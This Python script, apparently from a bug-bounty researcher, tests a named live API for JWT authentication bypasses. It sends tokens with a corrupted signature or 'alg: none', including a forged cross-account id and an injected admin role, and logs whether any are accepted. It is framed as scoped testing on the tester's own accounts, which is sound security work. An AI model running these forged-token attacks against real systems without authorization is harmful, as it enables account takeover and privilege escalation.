#!/usr/bin/env python3
"""SAQR CT API v3 tamper battery (own accounts only, handle header everywhere).
Base session: b@. Forged claims reference ONLY our own account ids
(a@ / b@) - no other users are touched. Evidence sanitized: no tokens logged.
"""
import base64, json, sys, time
from pathlib import Path
import requests

HANDLE = "xxssrf"
BASE = "https://corporatetools.onlineaccount.net"
SECRETS = Path("/home/z/my-project/secrets")
EVID = Path("/home/z/my-project/saqr-ai/runs/corporatetools/auth-attempts.jsonl")

A_ACCOUNT = "4cb02cb5-19b9-4251-96fd-977a9cd4deb6"
B_ACCOUNT = "397376bc-6280-421f-b684-c1fd633d10b3"

H = {"X-HackerOne-Handle": HANDLE,
     "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 SAQR-H1(handle:xxssrf)",
     "Accept": "application/json",
     "Referer": BASE + "/", "Origin": BASE}


def b64u(o): return base64.urlsafe_b64encode(json.dumps(o).encode()).rstrip(b"=").decode()
def b64ud(s): return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def load(label):
    return json.loads((SECRETS / f"ct-session-{label}.json").read_text())


def call(jar, token_override=None, path="/api/v3/client/account"):
    cookies = dict(jar)
    if token_override is not None:
        cookies["token"] = token_override
        cookies["secure_token"] = token_override
    r = requests.get(BASE + path, headers=H,
                     cookies={k: v for k, v in cookies.items()}, timeout=25)
    try:
        j = r.json()
        acct = (j.get("result") or {}).get("account") or {}
        returned = acct.get("id") or acct.get("account", {}).get("id")
    except Exception:
        returned = None
    return r.status_code, returned, len(r.text)


def log(rec):
    rec = dict(rec, ts=time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
    with EVID.open("a") as fh:
        fh.write(json.dumps(rec, ensure_ascii=False) + "\n")


def main():
    bjar = load("b")["cookies"]
    tok = bjar["token"]
    h64, p64, s64 = tok.split(".")
    header = json.loads(b64ud(h64))
    payload = json.loads(b64ud(p64))
    print("base:", header.get("alg"), "account:", payload.get("account_id")[:8], "email:", payload.get("eml"))

    results = []

    s, ret, ln = call(bjar)  # baseline
    results.append(("baseline-own-token", s, ret, ln))

    s, ret, ln = call(bjar, h64 + "." + p64 + "." + ("AAAA" + s64[4:]))
    results.append(("sig-corrupt", s, ret, ln))

    h0 = b64u({"alg": "none", "typ": "JWT"})
    s, ret, ln = call(bjar, h0 + "." + p64 + ".")
    results.append(("alg-none-own-claims", s, ret, ln))

    forged = dict(payload)
    forged["account_id"] = A_ACCOUNT
    forged["sub"] = A_ACCOUNT
    s, ret, ln = call(bjar, h0 + "." + b64u(forged) + ".")
    results.append(("alg-none-cross-to-a", s, ret, ln))

    adminp = dict(payload)
    adminp["resource_access"] = {"ctapi3": {"roles": ["admin"]}}
    s, ret, ln = call(bjar, h0 + "." + b64u(adminp) + ".")
    results.append(("alg-none-admin-role", s, ret, ln))

    # HS256-signed cross-account claim using weak-ish secret guesses is offline only;
    # no valid forge possible without the key - recorded as such.

    print("\n--- RESULTS (base session b@, account " + B_ACCOUNT[:8] + ") ---")
    verdict = "NO_BYPASS"
    for name, s, ret, ln in results:
        flag = ""
        if name in ("alg-none-cross-to-a",) and s == 200 and ret == A_ACCOUNT:
            flag = "  <-- CRITICAL: cross-account confirmed"
            verdict = "CRITICAL_CROSS_ACCOUNT"
        if "alg-none" in name and s == 200 and ret:
            flag = flag or "  <-- alg none accepted (check returned id)"
        print(f"{name}: status={s} returned_account={(ret or '-')[:8]} len={ln}{flag}")

    log({"target": "ct-api-v3", "action": "jwt-tamper-battery", "base": "b@",
         "results": [{"name": n, "status": s, "returned": (ret or "")[:8]} for n, s, ret, ln in results],
         "verdict": verdict})
    print("\nverdict:", verdict)
    return 0


if __name__ == "__main__":
    sys.exit(main())
